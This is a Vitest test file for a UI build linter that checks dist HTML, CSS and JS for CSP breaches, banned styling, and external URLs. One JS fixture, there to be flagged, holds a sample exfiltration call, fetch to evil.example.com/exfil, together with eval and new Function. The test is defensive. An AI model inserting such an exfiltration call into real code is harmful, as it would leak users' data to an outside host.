/**
 * UI Dist CSP, "Drawing Set" Art Direction (`UI-D1`), and Gzip Bundle Budget Gate Tests (`UI-D8`).
 */
import { describe, expect, it } from 'vitest';
import {
  auditUiDist,
  lintCssContent,
  lintDistJsContent,
  lintHtmlContent,
} from '../../tools/check-ui-dist';

describe('UI-D1 / UI-D8: check-ui-dist CSP, Art Direction & Budget Gate', () => {
  it('catches inline <style>, inline style="", inline <script>, absolute paths, and external URLs in HTML', () => {
    const badHtml = `<!doctype html><html><head>
      <style>body{color:red}</style>
      <link rel="stylesheet" href="/abs.css" />
      <link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=Inter" />
    </head><body>
      <div style="width:220px">x</div>
      <script>alert(1)</script>
      <script src="/abs.js"></script>
    </body></html>`;
    const errs = lintHtmlContent(badHtml, 'dist/index.html');
    expect(errs.some((e) => e.includes('<style>'))).toBe(true);
    expect(errs.some((e) => e.includes('style='))).toBe(true);
    expect(errs.some((e) => e.includes('inline <script>'))).toBe(true);
    expect(errs.some((e) => e.includes('relative "./"'))).toBe(true);
    expect(errs.some((e) => e.includes('fonts.googleapis.com'))).toBe(true);
  });

  it('catches banned Art-Direction CSS (glassmorphism, shadows, gradients) and external font URLs (UI-D1)', () => {
    const badCss = `
      .hud { backdrop-filter: blur(12px); box-shadow: 0 4px 12px #000; text-shadow: 0 0 8px cyan; }
      .hero { background: linear-gradient(90deg, #000, #111); }
      @font-face { src: url("https://cdn.example.com/plex.woff2"); }
    `;
    const errs = lintCssContent(badCss, 'static/rack-wall/dist/styles.css');
    expect(errs.some((e) => e.includes('backdrop-filter'))).toBe(true);
    expect(errs.some((e) => e.includes('box-shadow'))).toBe(true);
    expect(errs.some((e) => e.includes('text-shadow'))).toBe(true);
    expect(errs.some((e) => e.includes('linear-gradient'))).toBe(true);
    expect(errs.some((e) => e.includes('cdn.example.com'))).toBe(true);
  });

  it('catches eval(), new Function(), blob: URIs, and external URLs in bundled JS (UI-D8)', () => {
    const badJs = `
      const f = new Function("return 1");
      eval("1+1");
      const w = new Worker("blob:https://example.com/abc");
      fetch("https://evil.example.com/exfil");
    `;
    const errs = lintDistJsContent(badJs, 'static/rack-wall/dist/app.js');
    expect(errs.some((e) => e.includes('eval()'))).toBe(true);
    expect(errs.some((e) => e.includes('new Function()'))).toBe(true);
    expect(errs.some((e) => e.includes('blob:'))).toBe(true);
    expect(errs.some((e) => e.includes('evil.example.com'))).toBe(true);
  });

  it('passes cleanly on the real built static/*/dist bundles', () => {
    const res = auditUiDist(process.cwd());
    expect(res.violations).toEqual([]);
    expect(res.ok).toBe(true);
    expect(res.filesChecked).toBeGreaterThanOrEqual(4);
  });
});
